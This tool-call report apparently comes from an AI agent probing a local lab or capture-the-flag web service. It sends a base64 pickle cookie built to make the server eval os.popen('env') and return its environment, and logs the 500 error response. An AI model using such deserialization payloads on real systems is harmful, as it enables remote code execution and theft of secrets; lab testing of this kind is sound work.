# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: eval_env_pickle_probe
- **Call ID**: 3KtOTmQfKcpCR9PUJbHujdS1lGW

## Parameters

Parameter generation took **3.44s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"eval_env_pickle_probe","params":{"url":"http://127.0.0.1:32864/list","method":"GET","redirect-times":0,"timeout":15,"show-request":"yes","regexp-match":"(?i)error|exception|traceback|pickle|unpickling|flag|env","https":"auto"},"call_expectations":"~5s, 若服务端执行builtins.eval读取env则可能回显或延迟；500且4ms内返回则eval未执行，依据与valid_list节点结果差异判定unpickler行为"}

<|TOOL_PARAM_headers_qzy9p|>
Cookie: bookmarks=gASVQAAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIwkX19pbXBvcnRfXygib3MiKS5wb3BlbigiZW52IikucmVhZCgplIWUUpQu; user=c5d5831d22424551a7a0ccd378939311
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
<|TOOL_PARAM_headers_END_qzy9p|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: bookmarks=gASVQAAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIwkX19pbXBvcnRfXygib3MiKS5wb3BlbigiZW52IikucmVhZCgplIWUUpQu; user=c5d5831d22424551a7a0ccd378939311
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
https: auto
method: GET
redirect-times: 0
regexp-match: (?i)error|exception|traceback|pickle|unpickling|flag|env
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32864/list
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32864/list)
[info] request packet (333 bytes):
GET /list HTTP/1.1
Host: 127.0.0.1:32864
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: bookmarks=gASVQAAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlIwkX19pbXBvcnRfXygib3MiKS5wb3BlbigiZW52IikucmVhZCgplIWUUpQu; user=c5d5831d22424551a7a0ccd378939311


[info] remote 127.0.0.1:32864 is open
[info] dns: 183ns, connect: 334.7µs, server: 5.865689ms, total: 7.106662ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:333] saved to /home/djx/yakit-projects/temp/http-request-2029626997.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-1907743327.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Sat, 12 Dec 2026 01:30:17 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching regexp pattern: (?i)error|exception|traceback|pickle|unpickling|flag|env
[info] regexp match:
   1 > HTTP/1.1 500 INTERNAL SERVER ERROR
                                     ^~~~~
   2 | Date: Sat, 12 Dec 2026 01:30:17 GMT
   3 | Server: Apache/2.4.67 (Debian)
   4 | Cache-Control: public, max-age=0

[info] regexp match:
  10 | 
  11 | <!doctype html>
  12 | <html lang=en>
  13 > <title>500 Internal Server Error</title>
                                   ^~~~~~      
  14 | <h1>Internal Server Error</h1>
  15 | <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
  16 | 

[info] regexp match:
  11 | <!doctype html>
  12 | <html lang=en>
  13 | <title>500 Internal Server Error</title>
  14 > <h1>Internal Server Error</h1>
                            ^~~~~~   
  15 | <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
  16 | 

[info] regexp match:
  12 | <html lang=en>
  13 | <title>500 Internal Server Error</title>
  14 | <h1>Internal Server Error</h1>
  15 > <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
                                              ^~~~~~                                                                                                                    
  16 | 

[info] regexp match:
  12 | <html lang=en>
  13 | <title>500 Internal Server Error</title>
  14 | <h1>Internal Server Error</h1>
  15 > <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
                                                                                                                                            ^~~~~~                      
  16 | 

``````````

## STDERR

(empty)
